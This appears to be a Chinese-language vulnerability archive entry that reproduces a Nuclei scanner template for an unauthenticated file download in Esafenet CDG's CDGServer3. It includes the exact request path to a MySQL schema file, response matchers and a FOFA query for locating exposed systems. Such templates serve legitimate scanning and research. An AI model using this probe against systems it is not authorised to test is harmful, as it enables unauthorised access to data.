---
title: 'esafenet-mysql-fileread: Esafenet CDG mysql - File Read'
cve: ''
severity: 高危
type: ''
vendor: esafenet
product: esafenet-mysql
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/esafenet/esafenet-mysql-fileread.yaml
biupoc_url: https://poc.biu.life/ti/jYeXNVWvoF791sGtxs1pNZcbg_MWwjZi5z46gJdQ7Wlwuw5BtEeOCAwcAbHK-XyvieddaseKEabgGOZlVZ13FcbEASw
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/esafenet/esafenet-mysql-fileread.yaml
---

# esafenet-mysql-fileread: Esafenet CDG mysql - File Read

> 数据来源：[BiuPoC](https://poc.biu.life/ti/jYeXNVWvoF791sGtxs1pNZcbg_MWwjZi5z46gJdQ7Wlwuw5BtEeOCAwcAbHK-XyvieddaseKEabgGOZlVZ13FcbEASw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：esafenet-mysql
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

CDGServer3 Unauthorized File Download vulnerability is detected.

## PoC

```yaml
id: esafenet-mysql-fileread

info:
  name: Esafenet CDG mysql - File Read
  author: DhiyaneshDk
  severity: high
  description: |
    CDGServer3 Unauthorized File Download vulnerability is detected.
  metadata:
    verified: true
    max-request: 1
    fofa-query: title="电子文档安全管理系统"
    product: electronic_document_security_management_system
    vendor: esafenet
  tags: esafenet,lfi,mysql,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/CDGServer3/SQL/MYSQL/create_SmartSec_mysql.sql"

    max-size: 1000
    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "varchar"
          - "create table"
        condition: and

      - type: word
        part: header
        words:
          - "application/x-sql"

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100b43baae09a4edd4d96a02b49ed689319c48e90e90fab79a8db27699af6c3e3ca0221008d21052a0ad7f16ef9bd291fef40c77c6e2deb4dc2099e3c7365fc3290ec9ab0:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_esafenet-mysql-fileread-esafenet-cdg-mysql-file-read.yaml`](../../pocs/2025/2025_esafenet-mysql-fileread-esafenet-cdg-mysql-file-read.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/esafenet/esafenet-mysql-fileread.yaml
